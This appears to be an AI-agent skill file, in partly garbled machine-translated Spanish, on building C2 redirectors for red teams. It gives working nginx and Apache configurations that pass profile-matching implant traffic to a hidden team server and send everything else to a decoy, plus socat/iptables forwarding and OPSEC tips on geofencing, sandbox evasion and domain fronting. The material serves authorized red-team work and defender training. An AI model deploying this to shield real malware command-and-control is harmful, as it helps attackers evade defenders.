---
name: building-c2-redirector-infrastructure
description: Construye dumb-pipe y tráfico-filtering redirector de C2s con nginx (proxy_pass) y Apache (mod_rewrite), deriving filter reglas desde a Malleable C2 profile, capaing Let's Encrypt TLS, y applying OPSEC controles como domain fronting y UA/geo filtering. Usa cuando standing up red-team C2 que debe survive blue-team triage o ensuring solo profile-matching implante tráfico reaches the hidden team servidor.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- c2-infrastructure
- redirector
- nginx
- apache-mod-rewrite
- malleable-c2
- opsec
- tráfico-filtering
nist_csf:
- DE.CM-01
mitre_attack:
- T1090.002
---
# Construcción de infraestructura de redirector de C2

> **Autorizado para uso solo:** esta habilidad es para engagement de red-team autorizados, ejercicios de emulación adversaria y investigación defensiva. La infraestructura de comando-and-control es de doble uso; desplegar redirectors para controlar malware en sistemas que no estén explícitamente autorizados a probarlo es ilegal. Operar solo dentro de un ámbito acordado con un documento firmado de reglas-de-engagement, y decomisionar la infraestructura cuando finalice el engagement.

## Descripción general

Un redirector de C2 es un host intermediario que se sitúa entre los implantes de víctima y el servidor real del equipo. Los beacons conectan al dominio/IP público del redirector; este inspecciona cada solicitud y, o bien proxyea el tráfico legítimo de C2 hacia el servidor oculto del equipo, o lo desvía si no (escáneres, analistas del equipo azul, sandboxs) a un sitio benigno de decoy. Esto protege al servidor del equipo desde la detección, decomisión y atribución, y permite a los operadores rotar el punto de acceso público sin reconstrucción del backend. La técnica se mapea a MITRE ATT&CK **T1090.002 (Proxy: externo Proxy)** — los adversarios enrutan el C2 mediante un nodo intermediario para ocultar la verdadera origen.

Los redirectores vienen en dos tipos. **Dumb pipes** (socat, iptables NAT) reenvían ciegamente un puerto y proporcionan separación pero sin filtrado. **Smart/filtering redirectors** (nginx `proxy_pass`, Apache `mod_rewrite` con `[P]`, o herramientas específicas como RedWarden) analizan las solicitudes HTTP y solo reenvían el tráfico que coincide con el perfil de C2 malleable — URI correcta, usuario-Agent, encabezados — mientras envían lo demás a `302` hacia un sitio real. El registro de filtrado se deriva directamente desde el perfil de tráfico del framework de C2, por lo que ambos deben mantenerse sincronizados. Herramientas como `cs2modrewrite` automatizan la generación de reglas para Apache/nginx a partir del perfil Malleable de Cobalt Strike.

Esta habilidad cubre la construcción tanto de redirectores dumb como filtering con nginx y Apache, derivando las reglas de filtrado desde un perfil malleable, implementando TLS con Let's Encrypt y aplicando controles OPSEC (dominios categorizados, domain fronting/CDN fronting, validación de encabezados, filtro geográfico/UA) para infraestructura resistente y baja atribución.

## Cuándo usarlo

- Al establecer C2 de red-team que debe sobrevivir al triaje del equipo azul y solicitudes de decomisión de dominios.
- Separar el servidor oculto del equipo desde cualquier host expuesto a internet durante un engagement.
- Filtrar el tráfico de implantes para que solo las solicitudes coincidentes con el perfil lleguen al backend, desviando escáneres.
- Añadir terminación TLS, categorización de dominios y CDN/domain fronting a un listener HTTP(S).
- Enseñar a los defensores cómo se construye un C2 externo-proxy (T1090.002) para que puedan detectarlo.

## Requisitos previos

- Una o más instancias de VPS en la nube (el punto de acceso del redirector) y un host separado, firewallado, para el servidor del equipo.
- Un dominio registrado con DNS controlable, idealmente antiguo/categorizado.
- Root en el host del redirector. Instalar el servidor web y herramientas de TLS:
  ```bash
  # Debian/Ubuntu redirector
  sudo apt update
  sudo apt install -y nginx apache2 socat certbot python3-certbot-nginx git
  # Enable Apache proxy modules if using mod_rewrite redirector
  sudo a2enmod rewrite proxy proxy_http ssl headers
  ```
- El perfil Malleable C2 del framework de C2 (Cobalt Strike `.profile`, Sliver/Havoc HTTP profile) que defina URIs, usuario-Agent y encabezados.
- `cs2modrewrite` para generar automáticamente reglas a partir del perfil de Cobalt Strike:
  ```bash
  git clone https://github.com/threatexpress/cs2modrewrite
  ```
- Firewall el servidor del equipo para que solo acepte la IP fuente del redirector en el puerto C2.

## Objetivos

- Desplegar un redirector dumb-pipe (socat/iptables) para separación rápida de puertos.
- Desplegar un redirector reverse-proxy nginx claveado al perfil malleable.
- Desplegar un redirector Apache `mod_rewrite` con `[P]` proxying y `302` fallback decoy.
- Generar automáticamente las reglas del redirector a partir del perfil de Cobalt Strike con `cs2modrewrite`.
- Terminar TLS con Let's Encrypt y endurecer el punto de acceso público.
- Aplicar OPSEC: validación de encabezados/UA, filtrado geográfico, desvío de sandboxs y rotación de infraestructura.

## Mapeo de MITRE ATT&CK

| Technique ID | Nombre oficial | Relevancia |
|--------------|---------------|-----------|
| T1090.002 | Proxy: externo Proxy | El redirector es un nodo intermediario que proxyea el C2 para ocultar el servidor del equipo |
| T1090.004 | Proxy: Domain Fronting | CDN fronting enruta el tráfico de beacon mediante un dominio de alto reputación confiable |
| T1071.001 | Capa de protocolo de aplicación: Protocolos Web | El C2 se tunela sobre HTTP/HTTPS moldeado por el perfil malleable |
| T1573.002 | Canal cifrado: Criptografía asimétrica | La terminación TLS en el redirector cifra el canal del beacon |
| T1583.006 | Adquirir infraestructura: Servicios Web | Se adquieren VPS/CDN edges desechables para C2 resistente |

## Flujo de trabajo

### 1. Lab y firewall el servidor del equipo
Coloca el servidor del equipo en un host privado. Restringe su puerto C2 solo a la IP fuente del redirector.
```bash
# On the team server: only the redirector (203.0.113.10) may reach 443/tcp
sudo ufw default deny incoming
sudo ufw allow from 203.0.113.10 to any port 443 proto tcp
sudo ufw allow OpenSSH
sudo ufw enable
```

### 2. Redirector dumb-pipe (socat / iptables)
Para separación rápida sin filtrado, reenvía el puerto C2 al servidor del equipo.
```bash
# socat foreground forward of 443 -> team server
socat TCP4-LISTEN:443,fork,reuseaddr TCP4:10.0.0.2:443

# Or iptables DNAT (persistent)
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -A PREROUTING -p tcp --dport 443 -j DNAT --to-destination 10.0.0.2:443
iptables -t nat -A POSTROUTING -p tcp -d 10.0.0.2 --dport 443 -j MASQUERADE
```

### 3. Redirector reverse-proxy nginx con filtrado
Solo proxyea solicitudes cuyo URI coincida con el perfil malleable; envía lo demás a `302` hacia un decoy. Reemplaza la expresión regular y usuario-Agent con valores de tu perfil.
```nginx
# /etc/nginx/sites-available/redirector.conf
server {
    listen 443 ssl;
    server_name cdn.example.com;

    ssl_certificate     /etc/letsencrypt/live/cdn.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/cdn.example.com/privkey.pem;

    # Proxy ONLY profile-matching C2 URIs to the hidden team server
    location ~ ^/(api/v2/jobs|cm/[a-z0-9]+|push) {
        # Require the implant's exact User-Agent
        if ($http_user_agent != "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36") {
            return 302 https://www.legitimate-decoy.com/;
        }
        proxy_pass https://10.0.0.2;
        proxy_ssl_verify off;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $remote_addr;
    }

    # Everything else -> benign decoy
    location / {
        return 302 https://www.legitimate-decoy.com/;
    }
}
```
```bash
sudo ln -s /etc/nginx/sites-available/redirector.conf /etc/nginx/sites-enabled/
sudo nginx -t && sudo systemctl reload nginx
```

### 4. Redirector Apache mod_rewrite
La bandera `[P]` de Apache proxyea solicitudes coincidentes al servidor del equipo; las no coincidentes reciben un `302` redirect. Este es el formato que produce `cs2modrewrite`.
```apache
# /etc/apache2/sites-available/redirector.conf  (inside <VirtualHost *:443>)
RewriteEngine On
SSLProxyEngine On
# Require the implant User-Agent
RewriteCond %{HTTP_USER_AGENT} "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" [NC]
# Match valid C2 URIs (GET/POST/stager) from the malleable profile
RewriteCond %{REQUEST_URI} ^/(api/v2/jobs|cm/[a-z0-9]+|push)/?$
# Proxy to the hidden team server, preserving the URI
RewriteRule ^.*$ https://10.0.0.2%{REQUEST_URI} [P,L]
# Everything else -> decoy site
RewriteRule ^.*$ https://www.legitimate-decoy.com/ [R=302,L]
```
```bash
sudo a2ensite redirector && sudo apache2ctl configtest && sudo systemctl reload apache2
```

### 5. Generar reglas desde perfil malleable
Permite que `cs2modrewrite` construya las reglas de Apache o nginx directamente a partir del perfil de Cobalt Strike para que el filtro coincida exactamente con el tráfico del beacon.
```bash
cd cs2modrewrite
# Apache mod_rewrite rules
python3 cs2modrewrite.py -i havex.profile -c https://10.0.0.2 \
  -r https://www.legitimate-decoy.com -o /etc/apache2/redirect.rules
# nginx config
python3 cs2nginx.py -i havex.profile -c https://10.0.0.2 \
  -r https://www.legitimate-decoy.com -H cdn.example.com > /etc/nginx/sites-available/c2.conf
```

### 6. Terminar TLS con Let's Encrypt
Emite un certificado válido para que el HTTPS del beacon no lance advertencias TLS y el punto de acceso parezca legítimo.
```bash
sudo certbot --nginx -d cdn.example.com --agree-tos -m ops@example.com --redirect
# Verify auto-renewal
sudo certbot renew --dry-run
```

### 7. Aplicar controles OPSEC
Capa defensas contra análisis del equipo azul: valida encabezados, geofence al país objetivo, desvía sandboxs y rota puntos de acceso. Considera CDN/domain fronting (T1090.004) donde sea aplicable.
```bash
# Example: drop non-target geographies at the firewall with ipset/GeoIP,
# require a custom auth header in the profile, and rotate the redirector
# domain/IP on a schedule. Check the redirector only forwards matched traffic:
curl -k https://cdn.example.com/                       # expect 302 to decoy
curl -k -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
  https://cdn.example.com/api/v2/jobs                  # expect proxied response
```

## Herramientas y recursos

| herramienta | propósito | fuente |
|------|---------|--------|
| nginx | Redirector reverse-proxy con filtrado | https://nginx.org/ |
| Apache mod_rewrite | `[P]` proxy + `302` redirect decoy | https://httpd.apache.org/docs/current/mod/mod_rewrite.html |
| cs2modrewrite | Genera reglas de Apache/nginx desde perfil CS | https://github.com/threatexpress/cs2modrewrite |
| RedWarden | Redirector reverse-proxy con filtrado malleable-aware | https://github.com/mgeeky/RedWarden |
| redi | nginx + Let's Encrypt automatizado para C2 redirector | https://github.com/taherio/redi |
| socat | Forwarder TCP dumb-pipe | http://www.dest-unreach.org/socat/ |
| Let's Encrypt / certbot | Certificados TLS gratuitos | https://certbot.eff.org/ |
| ired.team | Referencia de infraestructura red-team | https://www.ired.team/offensive-security/red-team-infrastructure |

## Criterios de validación

- [ ] Servidor del equipo firewallado para aceptar solo la IP fuente del redirector en el puerto C2.
- [ ] Redirector desplegado (dumb pipe y/o reverse proxy con filtrado).
- [ ] Reglas de filtrado derivadas desde el perfil malleable real (URI + usuario-Agent + encabezados).
- [ ] Solicitudes no coincidentes devuelven un `302` a un sitio benigno de decoy (verificado con curl).
- [ ] Solicitudes del beacon coincidentes son proxyeadas al servidor oculto del equipo (verificadas con curl).
- [ ] Certificado TLS válido emitido y renovación automática confirmada.
- [ ] Controles OPSEC aplicados (validación UA/encabezados, geofencing, desvío de decoy).
- [ ] Categorización de dominios / CDN/domain fronting considerado donde sea aplicable.
- [ ] Plan documentado para rotación y decomisión de infraestructura.
- [ ] Todas las actividades confinadas al alcance del engagement autorizado.